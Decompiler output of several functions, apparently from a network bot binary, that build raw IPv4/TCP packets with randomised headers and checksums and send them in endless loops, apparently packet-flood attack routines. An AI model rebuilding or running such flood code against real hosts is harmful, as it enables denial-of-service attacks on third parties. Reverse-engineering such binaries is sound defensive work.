          DAT_000872bc = uVar38 ^ uVar36;
          DAT_000872d4 = uVar24 << 0xd | uVar38 >> 0x13;
          DAT_000872d0 = uVar38 << 0xd | uVar24 >> 0x13;
          iVar5 = FUN_0005dbe8(*puVar6);
          iVar9 = FUN_0005dbe8(puVar6[1]);
          iVar10 = FUN_0005dbe8(puVar6[2]);
          iVar11 = FUN_0005dbe8(puVar6[3]);
          iVar12 = FUN_0005dbe8(puVar6[4]);
          iVar13 = FUN_0005dbe8(puVar6[5]);
          iVar14 = FUN_0005dbe8(puVar6[6]);
          iVar15 = FUN_0005dbe8(puVar6[7]);
          iVar16 = FUN_0005dbe8(puVar6[8]);
          iVar17 = FUN_0005dbe8(puVar6[9]);
          uVar32 = iVar5 + iVar9 + iVar10 + iVar11 + iVar12 + iVar13 + iVar14 + iVar15 + iVar16 +
                   iVar17;
          if (0xffff < uVar32) {
            do {
              uVar32 = (uVar32 >> 0x10) + (uVar32 & 0xffff);
            } while (uVar32 >> 0x10 != 0);
          }
          auVar44 = ZEXT816(0);
          uVar35 = *(uint *)(puVar6 + 6);
          puVar6[0x12] = 0;
          puVar6[5] = ~(ushort)uVar32;
          uVar32 = 0;
          do {
            uVar37 = uVar32 + 8;
            auVar44 = VectorAdd(auVar44,*(undefined8 *)((int)puVar6 + uVar32 + 0x14),2,1);
            uVar32 = uVar37;
          } while ((uVar29 * 2 & 0xfffffff9) != uVar37);
          uVar43 = VectorAdd(auVar44._0_8_,auVar44._8_8_,4);
          iVar9 = (int)uVar43 + (int)((ulonglong)uVar43 >> 0x20);
          puVar18 = puVar6 + 10 + uVar23;
          iVar5 = local_38 + 0x14 + uVar23 * -2;
          uVar32 = local_38 + uVar23 * -2 + 0x16;
          if (uVar29 != uVar23) {
            do {
              uVar37 = uVar32;
              puVar19 = puVar18 + 1;
              uVar32 = uVar37 - 2;
              iVar9 = iVar9 + (uint)*puVar18;
              puVar18 = puVar19;
            } while (3 < uVar32);
            iVar5 = uVar37 - 4;
          }
          if (iVar5 == 1) {
            iVar9 = iVar9 + (uint)(byte)*puVar18;
          }
          iVar5 = FUN_0005db10(*(undefined1 *)((int)puVar6 + 9));
          uVar32 = iVar34 + (uVar35 >> 0x10) + (uVar35 & 0xffff) + (uVar28 >> 0x10) +
                   (uVar28 & 0xffff) + iVar9 + iVar5;
          if (0xffff < uVar32) {
            do {
              uVar32 = (uVar32 >> 0x10) + (uVar32 & 0xffff);
            } while (uVar32 >> 0x10 != 0);
          }
          puVar6[0x12] = ~(ushort)uVar32;
          FUN_0005dc84(iVar22,puVar6,local_38 + 0x28,0x4000,puVar33 + 2,0x10);
          iVar5 = *(int *)(param_1 + 0xc);
          iVar27 = iVar27 + 1;
        } while (iVar27 < iVar5);
      } while( true );
    }
    FUN_00063784(iVar22);
  }
  FUN_0005b1f4(0);
  FUN_00060e90();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_0003dce8 @ 0003dce8
// ---------------------------------------------------------

void FUN_0003dce8(int param_1)

{
  undefined2 uVar1;
  int iVar2;
  uint uVar3;
  undefined2 *puVar4;
  undefined4 uVar5;
  uint uVar6;
  uint uVar7;
  int iVar8;
  int iVar9;
  int iVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  undefined8 *puVar17;
  int iVar18;
  int iVar19;
  uint uVar20;
  uint uVar21;
  char *pcVar22;
  undefined8 *puVar23;
  uint uVar24;
  uint uVar25;
  uint uVar26;
  uint uVar27;
  char *pcVar28;
  ushort *puVar29;
  ushort *puVar30;
  uint uVar31;
  uint uVar32;
  uint uVar33;
  uint uVar34;
  uint uVar35;
  int iVar36;
  uint uVar37;
  int *piVar38;
  undefined1 auVar39 [16];
  undefined8 uVar40;
  uint local_60;
  uint local_58;
  uint local_54;
  uint local_48;
  uint local_44;
  uint local_40;
  uint local_3c;
  uint local_38;
  undefined4 local_34;
  int local_30;
  int local_2c;
  
  pcVar28 = *(char **)(param_1 + 0x18);
  if (pcVar28 == (char *)0x0) {
    uVar33 = 0;
    local_40 = 0x520;
    uVar31 = 0;
    goto LAB_0003de40;
  }
  uVar33 = 0;
  uVar31 = 0;
  if (*(int *)(param_1 + 0x10) < 1) {
LAB_0003dd6c:
    iVar18 = *(int *)(param_1 + 0x10);
    if (iVar18 < 1) goto LAB_0003ddd0;
LAB_0003dd8c:
    iVar19 = 0;
    pcVar22 = pcVar28;
    do {
      if (*pcVar22 == '\x01') {
        if (*(undefined2 **)(pcVar28 + iVar19 * 0xc + 4) != (undefined2 *)0x0) {
          uVar33 = FUN_0005dbe8(**(undefined2 **)(pcVar28 + iVar19 * 0xc + 4));
          goto LAB_0003ddd0;
        }
        break;
      }
      iVar19 = iVar19 + 1;
      pcVar22 = pcVar22 + 0xc;
    } while (iVar18 != iVar19);
    uVar33 = 0;
    iVar18 = *(int *)(param_1 + 0x10);
  }
  else {
    iVar18 = 0;
    pcVar22 = pcVar28;
    do {
      if (*pcVar22 == '\0') {
        if (*(undefined2 **)(pcVar28 + iVar18 * 0xc + 4) != (undefined2 *)0x0) {
          uVar31 = FUN_0005dbe8(**(undefined2 **)(pcVar28 + iVar18 * 0xc + 4));
          goto LAB_0003dd6c;
        }
        break;
      }
      iVar18 = iVar18 + 1;
      pcVar22 = pcVar22 + 0xc;
    } while (*(int *)(param_1 + 0x10) != iVar18);
    uVar31 = 0;
    iVar18 = *(int *)(param_1 + 0x10);
    if (0 < iVar18) goto LAB_0003dd8c;
LAB_0003ddd0:
    iVar18 = *(int *)(param_1 + 0x10);
  }
  if (iVar18 < 1) {
    local_40 = 0x520;
  }
  else {
    local_40 = 0x520;
    iVar19 = 0;
    pcVar22 = pcVar28;
    do {
      if (*pcVar22 == '\x02') {
        if (*(undefined2 **)(pcVar28 + iVar19 * 0xc + 4) != (undefined2 *)0x0) {
          local_40 = FUN_0005dbe8(**(undefined2 **)(pcVar28 + iVar19 * 0xc + 4));
        }
        break;
      }
      iVar19 = iVar19 + 1;
      pcVar22 = pcVar22 + 0xc;
    } while (iVar18 != iVar19);
  }
LAB_0003de40:
  iVar18 = FUN_0005b388(*(undefined4 *)(param_1 + 0xc),4);
  if ((iVar18 != 0) && (iVar19 = FUN_0005ddb4(2,3,6), iVar19 != -1)) {
    local_34 = 1;
    iVar2 = FUN_0005dcb4(iVar19,0,3,&local_34,4);
    if (iVar2 != -1) {
      iVar2 = *(int *)(param_1 + 0xc);
      if (0 < iVar2) {
        uVar3 = (local_40 + 0x12 >> 1) + 1;
        uVar34 = uVar3 & 0xfffffffc;
        iVar36 = 0;
        do {
          iVar2 = *(int *)(param_1 + 0x14);
          puVar4 = (undefined2 *)FUN_0005b388(0x5e6,1);
          *(undefined2 **)(iVar18 + iVar36 * 4) = puVar4;
          FUN_00061b28(puVar4 + 5,0,0x5dc);
          puVar4[4] = 0x640;
          *puVar4 = 0x45;
          puVar4[2] = (short)DAT_000872d0 + (short)DAT_000872b8;
          uVar26 = DAT_000872c0 ^ DAT_000872d0;
          uVar32 = DAT_000872c4 ^ DAT_000872d4;
          uVar20 = DAT_000872c8 ^ DAT_000872b8;
          DAT_000872c8 = uVar20 ^ DAT_000872c0 << 0x11;
          DAT_000872d0 = uVar32 << 0xd | uVar26 >> 0x13;
          DAT_000872d4 = uVar26 << 0xd | uVar32 >> 0x13;
          uVar6 = DAT_000872c4 << 0x11;
          DAT_000872c4 = DAT_000872cc ^ DAT_000872bc ^ DAT_000872c4;
          DAT_000872cc = DAT_000872cc ^ DAT_000872bc ^ (uVar6 | DAT_000872c0 >> 0xf);
          DAT_000872b8 = uVar26 ^ DAT_000872b8;
          DAT_000872bc = uVar32 ^ DAT_000872bc;
          DAT_000872c0 = uVar20 ^ DAT_000872c0;
          uVar1 = FUN_0005db10(local_40 + 0x28 & 0xffff);
          puVar4[1] = uVar1;
          puVar4[3] = 0;
          uVar5 = FUN_00052090();
          *(undefined4 *)(puVar4 + 6) = uVar5;
          local_3c = DAT_000872c0;
          local_44 = DAT_000872bc;
          *(undefined4 *)(puVar4 + 8) = *(undefined4 *)(iVar2 + iVar36 * 0x18);
          puVar23 = (undefined8 *)(puVar4 + 10);
          if (uVar33 == 0) {
            uVar20 = local_3c ^ DAT_000872d0;
            local_48 = DAT_000872cc ^ local_44 ^ (DAT_000872c4 << 0x11 | local_3c >> 0xf);
            uVar26 = DAT_000872c4 ^ DAT_000872d4;
            local_38 = DAT_000872cc ^ local_44 ^ DAT_000872c4;
            local_58 = uVar20 << 0xd | uVar26 >> 0x13;
            local_60 = uVar26 << 0xd | uVar20 >> 0x13;
            uVar20 = uVar20 ^ DAT_000872b8;
            local_54 = DAT_000872c8 ^ DAT_000872b8 ^ local_3c << 0x11;
            uVar6 = DAT_000872d0 + DAT_000872b8 & 0xffff;
            local_3c = DAT_000872c8 ^ DAT_000872b8 ^ local_3c;
            local_44 = uVar26 ^ local_44;
          }
          else {
            local_38 = DAT_000872c4;
            local_54 = DAT_000872c8;
            local_48 = DAT_000872cc;
            uVar6 = uVar33;
            uVar20 = DAT_000872b8;
            local_60 = DAT_000872d0;
            local_58 = DAT_000872d4;
          }
          uVar1 = FUN_0005db10(uVar6);
          *(undefined2 *)puVar23 = uVar1;
          uVar6 = uVar31;
          if (uVar31 == 0) {
            uVar32 = local_48 ^ local_44;
            local_48 = uVar32 ^ (local_38 << 0x11 | local_3c >> 0xf);
            uVar6 = local_38 ^ local_58;
            uVar35 = local_3c ^ local_60;
            local_44 = uVar6 ^ local_44;
            local_58 = uVar35 << 0xd | uVar6 >> 0x13;
            uVar26 = local_60 + uVar20;
            local_60 = uVar6 << 0xd | uVar35 >> 0x13;
            uVar6 = local_54 ^ uVar20;
            local_54 = uVar6 ^ local_3c << 0x11;
            local_3c = uVar6 ^ local_3c;
            local_38 = uVar32 ^ local_38;
            uVar6 = uVar26 & 0xffff;
            uVar20 = uVar35 ^ uVar20;
          }
          uVar1 = FUN_0005db10(uVar6);
          puVar4[0xb] = uVar1;
          *(uint *)(puVar4 + 0xe) = local_60 + uVar20 & 0xffff;
          puVar4[0x10] = puVar4[0x10] & 0xc00f | 0x1050;
          local_60 = local_3c ^ local_60;
          uVar35 = local_60 ^ uVar20;
          local_58 = local_38 ^ local_58;
          uVar27 = local_58 << 0xd | local_60 >> 0x13;
          *(uint *)(puVar4 + 0xc) = uVar27 + uVar35 & 0xffff;
          uVar6 = local_54 ^ uVar20 ^ local_3c;
          uVar27 = uVar6 ^ uVar27;
          uVar26 = local_48 ^ local_44 ^ local_38;
          uVar24 = uVar26 ^ (local_60 << 0xd | local_58 >> 0x13);
          uVar7 = uVar27 ^ uVar35;
          uVar21 = uVar24 << 0xd | uVar27 >> 0x13;
          puVar4[0x11] = (short)uVar21 + (short)uVar7;
          uVar32 = local_48 ^ local_44 ^ (local_38 << 0x11 | local_3c >> 0xf) ^ local_58 ^ local_44;
          uVar25 = uVar32 ^ uVar26;
          uVar37 = uVar25 ^ (uVar27 << 0xd | uVar24 >> 0x13);
          uVar35 = local_54 ^ uVar20 ^ local_3c << 0x11 ^ uVar35;
          uVar20 = uVar35 ^ uVar6;
          uVar21 = uVar20 ^ uVar21;
          uVar27 = uVar37 << 0xd | uVar21 >> 0x13;
          DAT_000872d4 = uVar21 << 0xd | uVar37 >> 0x13;
          uVar24 = uVar24 ^ local_58 ^ local_44;
          uVar26 = uVar32 ^ (uVar26 << 0x11 | uVar6 >> 0xf) ^ uVar24;
          DAT_000872bc = uVar37 ^ uVar24;
          uVar21 = uVar21 ^ uVar7;
          DAT_000872cc = uVar26 ^ (uVar25 << 0x11 | uVar20 >> 0xf);
          uVar7 = uVar35 ^ uVar6 << 0x11 ^ uVar7;
          DAT_000872c8 = uVar7 ^ uVar20 << 0x11;
          uVar7 = uVar7 ^ uVar20;
          uVar26 = uVar26 ^ uVar25;
          uVar20 = 0;
          uVar6 = uVar21;
          local_44 = DAT_000872c8;
          local_3c = DAT_000872cc;
          local_38 = DAT_000872d4;
          if (local_40 < 8) {
            DAT_000872b8 = uVar21;
            DAT_000872c0 = uVar7;
            DAT_000872c4 = uVar26;
            DAT_000872d0 = uVar27;
            local_58 = DAT_000872bc;
            if (local_40 != 0) {
LAB_0003e474:
              DAT_000872c0 = DAT_000872c8 ^ uVar21 ^ uVar7;
              DAT_000872c8 = DAT_000872c8 ^ uVar21 ^ uVar7 << 0x11;
              uVar6 = uVar7 ^ uVar27;
              DAT_000872cc = local_3c ^ local_58 ^ (uVar26 << 0x11 | uVar7 >> 0xf);
              DAT_000872c4 = local_3c ^ local_58 ^ uVar26;
              uVar26 = uVar26 ^ local_38;
              DAT_000872bc = uVar26 ^ local_58;
              DAT_000872d4 = uVar6 << 0xd | uVar26 >> 0x13;
              DAT_000872b8 = uVar6 ^ uVar21;
              DAT_000872d0 = uVar26 << 0xd | uVar6 >> 0x13;
              local_30 = uVar27 + uVar21;
              local_2c = local_38 + local_58 + (uint)CARRY4(uVar27,uVar21);
              FUN_00036ff0((int)puVar4 + uVar20 + 0x28,&local_30,local_40 - uVar20);
            }
          }
          else {
            do {
              piVar38 = (int *)((int)puVar4 + uVar20 + 0x28);
              *piVar38 = uVar27 + uVar6;
              piVar38[1] = local_38 + DAT_000872bc + (uint)CARRY4(uVar27,uVar6);
              local_3c = local_3c ^ DAT_000872bc;
              DAT_000872cc = local_3c ^ (uVar26 << 0x11 | uVar7 >> 0xf);
              uVar21 = uVar7 ^ uVar27;
              local_38 = uVar26 ^ local_38;
              DAT_000872d4 = uVar21 << 0xd | local_38 >> 0x13;
              uVar27 = local_38 << 0xd | uVar21 >> 0x13;
              uVar21 = uVar21 ^ uVar6;
              DAT_000872bc = local_38 ^ DAT_000872bc;
              uVar32 = uVar20 + 0x10;
              uVar20 = uVar20 + 8;
              DAT_000872c8 = local_44 ^ uVar6 ^ uVar7 << 0x11;
              uVar7 = local_44 ^ uVar6 ^ uVar7;
              uVar26 = local_3c ^ uVar26;
              uVar6 = uVar21;
              local_44 = DAT_000872c8;
              local_3c = DAT_000872cc;
              local_38 = DAT_000872d4;
            } while (uVar32 <= local_40);
            DAT_000872b8 = uVar21;
            DAT_000872c0 = uVar7;
            DAT_000872c4 = uVar26;
            DAT_000872d0 = uVar27;
            local_58 = DAT_000872bc;
            if (uVar20 < local_40) goto LAB_0003e474;
          }
          puVar4[5] = 0;
          iVar2 = FUN_0005dbe8(*puVar4);
          iVar8 = FUN_0005dbe8(puVar4[1]);
          iVar9 = FUN_0005dbe8(puVar4[2]);
          iVar10 = FUN_0005dbe8(puVar4[3]);
          iVar11 = FUN_0005dbe8(puVar4[4]);
          iVar12 = FUN_0005dbe8(puVar4[5]);
          iVar13 = FUN_0005dbe8(puVar4[6]);
          iVar14 = FUN_0005dbe8(puVar4[7]);
          iVar15 = FUN_0005dbe8(puVar4[8]);
          iVar16 = FUN_0005dbe8(puVar4[9]);
          uVar6 = iVar2 + iVar8 + iVar9 + iVar10 + iVar11 + iVar12 + iVar13 + iVar14 + iVar15 +
                  iVar16;
          if (0xffff < uVar6) {
            do {
              uVar6 = (uVar6 >> 0x10) + (uVar6 & 0xffff);
            } while (uVar6 >> 0x10 != 0);
          }
          auVar39 = ZEXT816(0);
          uVar20 = *(uint *)(puVar4 + 6);
          uVar26 = *(uint *)(puVar4 + 8);
          puVar4[0x12] = 0;
          puVar4[5] = ~(ushort)uVar6;
          puVar17 = puVar23;
          uVar6 = uVar34;
          do {
            uVar40 = *puVar17;
            puVar17 = puVar17 + 1;
            uVar6 = uVar6 - 4;
            auVar39 = VectorAdd(auVar39,uVar40,2,1);
          } while (uVar6 != 0);
          uVar40 = VectorAdd(auVar39._0_8_,auVar39._8_8_,4);
          iVar9 = (int)uVar40 + (int)((ulonglong)uVar40 >> 0x20);
          puVar29 = (ushort *)((int)puVar23 + uVar34 * 2);
          iVar8 = FUN_0005db10(local_40 + 0x14 & 0xffff);
          iVar2 = local_40 + 0x14 + uVar34 * -2;
          uVar6 = local_40 + uVar34 * -2 + 0x16;
          if (uVar3 != uVar34) {
            do {
              uVar32 = uVar6;
              puVar30 = puVar29 + 1;
              uVar6 = uVar32 - 2;
              iVar9 = iVar9 + (uint)*puVar29;
              puVar29 = puVar30;
            } while (3 < uVar6);
            iVar2 = uVar32 - 4;
          }
          if (iVar2 == 1) {
            iVar9 = iVar9 + (uint)(byte)*puVar29;
          }
          iVar2 = FUN_0005db10(*(undefined1 *)((int)puVar4 + 9));
          uVar6 = iVar8 + (uVar20 >> 0x10) + (uVar20 & 0xffff) + (uVar26 >> 0x10) +
                  (uVar26 & 0xffff) + iVar9 + iVar2;
          if (0xffff < uVar6) {
            do {
              uVar6 = (uVar6 >> 0x10) + (uVar6 & 0xffff);
            } while (uVar6 >> 0x10 != 0);
          }
          iVar2 = *(int *)(param_1 + 0xc);
          iVar36 = iVar36 + 1;
          puVar4[0x12] = ~(ushort)uVar6;
        } while (iVar36 < iVar2);
      }
      do {
        do {
        } while (iVar2 < 1);
        iVar36 = 0;
        iVar8 = 8;
        do {
          FUN_0005dc84(iVar19,*(undefined4 *)(iVar18 + iVar36 * 4),local_40 + 0x28,0x4000,
                       *(int *)(param_1 + 0x14) + iVar8,0x10);
          iVar2 = *(int *)(param_1 + 0xc);
          iVar36 = iVar36 + 1;
          iVar8 = iVar8 + 0x18;
        } while (iVar36 < iVar2);
      } while( true );
    }
    FUN_00063784(iVar19);
  }
  FUN_0005b1f4(0);
  FUN_00060e90();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_0003f064 @ 0003f064
// ---------------------------------------------------------

void FUN_0003f064(int param_1)

{
  bool bVar1;
  char cVar2;
  char cVar3;
  short sVar4;
  undefined2 uVar5;
  int iVar6;
  int iVar7;
  int iVar8;
  uint uVar9;
  uint uVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  undefined4 uVar21;
  int iVar22;
  int iVar23;
  undefined8 *puVar24;
  char *pcVar25;
  int extraout_r2;
  int extraout_r2_00;
  uint uVar26;
  ushort *puVar27;
  ushort *puVar28;
  uint uVar29;
  uint uVar30;
  uint *puVar31;
  uint uVar32;
  char *pcVar33;
  undefined8 *puVar34;
  uint uVar35;
  undefined4 *puVar36;
  byte bVar37;
  int iVar38;
  uint uVar39;
  bool bVar40;
  bool bVar41;
  bool bVar42;
  undefined1 auVar43 [16];
  undefined8 uVar44;
  undefined8 uVar45;
  uint local_1b0;
  uint local_1a4;
  int local_1a0;
  int local_194;
  uint local_190;
  uint local_188;
  int local_17c;
  undefined4 local_160;
  int local_158;
  int local_154;
  short local_144;
  undefined2 local_142;
  undefined4 local_140;
  uint local_13c;
  ushort local_138;
  undefined2 local_136;
  undefined4 local_54;
  undefined1 auStack_50 [4];
  uint local_4c;
  undefined2 local_40;
  short local_3e;
  uint local_3c;
  undefined4 local_30;
  uint local_2c [2];
  
  pcVar33 = *(char **)(param_1 + 0x18);
  bVar40 = false;
  local_2c[0] = 0;
  if (pcVar33 == (char *)0x0) {
    uVar35 = 0x200;
    bVar1 = true;
    local_1b0 = 0;
    iVar22 = 0;
    local_17c = 0;
    local_188 = 0;
    local_1a0 = 0;
    local_1a4 = 0;
    local_160 = 0;
    local_190 = 0;
    bVar42 = true;
  }
  else {
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar22 = 0;
      pcVar25 = pcVar33;
      do {
        if (*pcVar25 == '\0') {
          if (*(undefined2 **)(pcVar33 + iVar22 * 0xc + 4) != (undefined2 *)0x0) {
            local_160 = FUN_0005dbe8(**(undefined2 **)(pcVar33 + iVar22 * 0xc + 4));
            goto LAB_0003f118;
          }
          break;
        }
        iVar22 = iVar22 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
    }
    local_160 = 0;
LAB_0003f118:
    uVar35 = 0x200;
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar22 = 0;
      pcVar25 = pcVar33;
      do {
        if (*pcVar25 == '\x02') {
          if (*(undefined2 **)(pcVar33 + iVar22 * 0xc + 4) != (undefined2 *)0x0) {
            uVar35 = FUN_0005dbe8(**(undefined2 **)(pcVar33 + iVar22 * 0xc + 4));
          }
          break;
        }
        iVar22 = iVar22 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
    }
    iVar22 = 0;
    local_190 = 0;
    local_1a4 = 0;
    pcVar25 = pcVar33;
    if (0 < *(int *)(param_1 + 0x10)) {
      do {
        if (*pcVar25 == '\x03') {
          if (*(undefined2 **)(pcVar33 + iVar22 * 0xc + 4) != (undefined2 *)0x0) {
            local_1a4 = FUN_0005dbe8(**(undefined2 **)(pcVar33 + iVar22 * 0xc + 4));
            goto LAB_0003f1d0;
          }
          break;
        }
        iVar22 = iVar22 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
      local_1a4 = 0;
    }
LAB_0003f1d0:
    if (*(int *)(param_1 + 0x10) < 1) {
LAB_0003f220:
      iVar22 = *(int *)(param_1 + 0x10);
    }
    else {
      iVar22 = 0;
      pcVar25 = pcVar33;
      do {
        if (*pcVar25 == '\x04') {
          if (*(undefined2 **)(pcVar33 + iVar22 * 0xc + 4) != (undefined2 *)0x0) {
            local_190 = FUN_0005dbe8(**(undefined2 **)(pcVar33 + iVar22 * 0xc + 4));
            goto LAB_0003f220;
          }
          break;
        }
        iVar22 = iVar22 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
      local_190 = 0;
      iVar22 = *(int *)(param_1 + 0x10);
    }
    if (0 < iVar22) {
      iVar23 = 0;
      pcVar25 = pcVar33;
      do {
        if (*pcVar25 == '\t') {
          if (*(undefined4 **)(pcVar33 + iVar23 * 0xc + 4) != (undefined4 *)0x0) {
            local_1a0 = FUN_0005dbe0(**(undefined4 **)(pcVar33 + iVar23 * 0xc + 4));
            goto LAB_0003f288;
          }
          break;
        }
        iVar23 = iVar23 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (iVar22 != iVar23);
    }
    local_1a0 = 0;
LAB_0003f288:
    cVar2 = '\x01';
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar22 = 0;
      pcVar25 = pcVar33;
      do {
        if (*pcVar25 == '\x05') {
          if (*(undefined4 **)(pcVar33 + iVar22 * 0xc + 4) != (undefined4 *)0x0) {
            cVar2 = FUN_0005dbe0(**(undefined4 **)(pcVar33 + iVar22 * 0xc + 4));
          }
          break;
        }
        iVar22 = iVar22 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
    }
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar22 = 0;
      pcVar25 = pcVar33;
      do {
        if (*pcVar25 == '\x06') {
          local_17c = *(int *)(pcVar33 + iVar22 * 0xc + 4);
          local_188 = *(uint *)(pcVar33 + iVar22 * 0xc + 8);
          goto LAB_0003f328;
        }
        iVar22 = iVar22 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
    }
    local_17c = 0;
    local_188 = 0;
LAB_0003f328:
    bVar1 = true;
    bVar42 = true;
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar22 = 0;
      pcVar25 = pcVar33;
      do {
        if (*pcVar25 == '\f') {
          bVar42 = true;
          if (*(undefined4 **)(pcVar33 + iVar22 * 0xc + 4) != (undefined4 *)0x0) {
            cVar3 = FUN_0005dbe0(**(undefined4 **)(pcVar33 + iVar22 * 0xc + 4));
            bVar42 = cVar3 == '\0';
          }
          goto LAB_0003f3a0;
        }
        iVar22 = iVar22 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
      bVar42 = true;
    }
LAB_0003f3a0:
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar22 = 0;
      pcVar25 = pcVar33;
      do {
        if (*pcVar25 == '\r') {
          if (*(undefined4 **)(pcVar33 + iVar22 * 0xc + 4) != (undefined4 *)0x0) {
            cVar3 = FUN_0005dbe0(**(undefined4 **)(pcVar33 + iVar22 * 0xc + 4));
            bVar1 = cVar3 == '\0';
          }
          break;
        }
        iVar22 = iVar22 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
    }
    iVar22 = 0;
    uVar30 = 0;
    local_1b0 = 0;
    pcVar25 = pcVar33;
    if (*(int *)(param_1 + 0x10) < 1) {
LAB_0003f454:
      iVar22 = *(int *)(param_1 + 0x10);
    }
    else {
      do {
        if (*pcVar25 == '\a') {
          if (*(undefined4 **)(pcVar33 + iVar22 * 0xc + 4) != (undefined4 *)0x0) {
            uVar30 = FUN_0005dbe0(**(undefined4 **)(pcVar33 + iVar22 * 0xc + 4));
            goto LAB_0003f454;
          }
          break;
        }
        iVar22 = iVar22 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
      uVar30 = 0;
      iVar22 = *(int *)(param_1 + 0x10);
    }
    if (0 < iVar22) {
      iVar23 = 0;
      pcVar25 = pcVar33;
      do {
        if (*pcVar25 == '\b') {
          local_1b0 = 0;
          if ((((*(undefined4 **)(pcVar33 + iVar23 * 0xc + 4) != (undefined4 *)0x0) &&
               (uVar32 = FUN_0005dbe0(**(undefined4 **)(pcVar33 + iVar23 * 0xc + 4)),
               uVar30 < uVar32)) && (uVar30 != 0)) &&
             (uVar32 = uVar32 + 1, local_1b0 = uVar30, uVar30 < uVar32)) {
            uVar9 = DAT_000872c8 ^ DAT_000872b8;
            DAT_000872c8 = uVar9 ^ DAT_000872c0 << 0x11;
            uVar29 = DAT_000872cc ^ DAT_000872bc;
            uVar26 = DAT_000872c0 ^ DAT_000872d0;
            uVar10 = DAT_000872c4 ^ DAT_000872d4;
            DAT_000872cc = uVar29 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
            bVar40 = CARRY4(DAT_000872d0,DAT_000872b8);
            iVar23 = DAT_000872d0 + DAT_000872b8;
            iVar22 = DAT_000872d4 + DAT_000872bc;
            DAT_000872b8 = uVar26 ^ DAT_000872b8;
            DAT_000872bc = uVar10 ^ DAT_000872bc;
            DAT_000872c0 = uVar9 ^ DAT_000872c0;
            DAT_000872c4 = uVar29 ^ DAT_000872c4;
            DAT_000872d0 = uVar10 << 0xd | uVar26 >> 0x13;
            DAT_000872d4 = uVar26 << 0xd | uVar10 >> 0x13;
            FUN_00037550(iVar23,iVar22 + (uint)bVar40,(uVar32 - uVar30) + 1,
                         (uint)(0xfffffffe < uVar32 - uVar30) - (uint)(uVar32 < uVar30));
            local_1b0 = uVar30 + extraout_r2;
          }
          goto LAB_0003f5ac;
        }
        iVar23 = iVar23 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (iVar22 != iVar23);
      local_1b0 = 0;
    }
LAB_0003f5ac:
    iVar22 = 0;
    bVar40 = cVar2 == '\0';
    if (cVar2 == '\0') {
      uVar30 = local_188;
      if (local_17c == 0) {
        uVar30 = uVar35;
      }
      iVar22 = FUN_0003a1cc(uVar30 & 0xffff,local_1a4,local_190,local_17c,local_2c);
    }
  }
  iVar23 = FUN_0005b388(*(undefined4 *)(param_1 + 0xc),0x2010);
  iVar6 = FUN_0005ddb4(2,3,6);
  if (iVar6 != -1) {
    local_30 = 1;
    iVar7 = FUN_0005dcb4(iVar6,0,3,&local_30,4);
    if (iVar7 != -1) {
      iVar7 = *(int *)(param_1 + 0xc);
      if (0 < iVar7) {
        iVar38 = 0;
        do {
          while (iVar7 = FUN_0005ddb4(2,1,0), iVar7 != -1) {
            uVar30 = FUN_0005b224(iVar7,3,0);
            FUN_0005b224(iVar7,4,uVar30 | 0x800);
            puVar31 = (uint *)(*(int *)(param_1 + 0x14) + iVar38 * 0x18);
            if ((char)puVar31[1] == ' ') {
              local_3c = *puVar31;
            }
            else {
              bVar37 = 0x20 - (char)puVar31[1];
              uVar30 = FUN_0005db08(-1 << (uint)bVar37);
              uVar9 = DAT_000872c0 ^ DAT_000872d0;
              uVar10 = DAT_000872c4 ^ DAT_000872d4;
              uVar39 = DAT_000872cc ^ DAT_000872bc;
              uVar29 = DAT_000872c8 ^ DAT_000872b8;
              DAT_000872c8 = uVar29 ^ DAT_000872c0 << 0x11;
              DAT_000872d4 = uVar9 << 0xd | uVar10 >> 0x13;
              uVar26 = puVar31[3];
              DAT_000872cc = uVar39 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
              uVar32 = DAT_000872d0 + DAT_000872b8;
              DAT_000872b8 = uVar9 ^ DAT_000872b8;
              DAT_000872bc = uVar10 ^ DAT_000872bc;
              DAT_000872c0 = uVar29 ^ DAT_000872c0;
              DAT_000872c4 = uVar39 ^ DAT_000872c4;
              DAT_000872d0 = uVar10 << 0xd | uVar9 >> 0x13;
              local_3c = FUN_0005db08(uVar32 & ~(-1 << (uint)bVar37));
              local_3c = local_3c | uVar26 & uVar30;
              puVar31[3] = local_3c;
              *puVar31 = local_3c;
            }
            local_40 = 2;
            local_3e = FUN_0005db10(local_160);
            FUN_0005da54(iVar7,&local_40);
            uVar44 = FUN_00063720();
            do {
              local_54 = 0x10;
              iVar8 = FUN_0005dc20(iVar6,&local_158,0x100,0x4000,auStack_50,&local_54);
              uVar32 = local_4c;
              uVar30 = local_13c;
              uVar5 = local_142;
              sVar4 = local_144;
              if (iVar8 == -1) break;
              if (((0x28 < iVar8) && (local_4c == local_3c)) && (local_144 == local_3e)) {
